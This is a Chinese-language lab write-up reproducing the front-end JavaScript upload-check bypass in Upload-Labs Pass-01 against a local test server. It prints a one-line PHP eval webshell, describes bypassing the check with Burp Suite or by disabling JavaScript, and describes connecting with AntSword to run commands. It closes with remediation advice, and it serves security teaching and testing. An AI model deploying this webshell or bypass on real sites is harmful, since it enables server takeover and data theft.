# Upload-Labs-01 前端 JS 校验绕过 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 文件上传 —— 前端 JavaScript 校验绕过 |
| 风险等级 | 高危（可直接上传 Webshell） |
| 影响范围 | 仅依赖前端 JS 校验文件后缀的上传点 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17），Upload-Labs 部署于 `http://127.0.0.1:83/upload-labs`
- **攻击机**：本机（Burp Suite、蚁剑）
- **辅助工具**：浏览器（禁用 JS 功能 / 开发者工具）

## 3. 漏洞原理分析

Pass-01 的校验逻辑完全位于前端。页面源代码显示，`checkFile()` 通过 JavaScript 获取文件名，并仅允许 `.jpg`、`.png`、`.gif` 后缀。

由于前端校验可直接被用户绕过（如禁用 JS 或直接修改前端代码），且后端未做任何文件类型校验，攻击者可直接上传任意后缀的恶意脚本。

## 4. 复现步骤

### 4.1 构造 Payload

创建一句话木马文件 `shell.php`，内容为：

```php
<?php @eval($_POST['x']);?>
```

### 4.2 上传绕过

**方法一（Burp 改包）**：

先将木马文件重命名为 `shell.jpg`，在页面正常选择并点击上传，同时使用 Burp Suite 拦截数据包，将文件名 `shell.jpg` 修改为 `shell.php`，放行数据包。

**方法二（禁用 JS）**：

在浏览器中禁用 JavaScript 功能，直接选择 `shell.php` 并点击上传。

### 4.3 验证执行

- 访问上传后的文件路径 `http://127.0.0.1:83/upload-labs/upload/shell.php`，页面显示空白（说明 PHP 已成功解析）
- 打开蚁剑，URL 填 `http://127.0.0.1:83/upload-labs/upload/shell.php`，密码填 `x`，连接成功。执行系统命令确认权限

## 5. 风险分析

- 前端校验形同虚设，攻击者可轻松上传 Webshell
- 获取 Webshell 后可直接控制服务器，进行数据窃取、内网横向移动等恶意操作

## 6. 修复建议

- **彻底移除前端校验依赖**：前端体验优化可保留，但绝不能替代后端校验
- **后端白名单校验**：在后端仅允许业务所需的图片后缀（如 jpg、png、gif）
- **文件重命名与内容校验**：对上传文件进行随机重命名，并使用 `getimagesize()` 等函数校验文件头
- **禁用执行权限**：在服务器配置中取消上传目录的脚本执行权限

## 7. 参考资料

- Upload-Labs 源码（`Pass-01/index.php`）
- OWASP File Upload Prevention Cheat Sheet
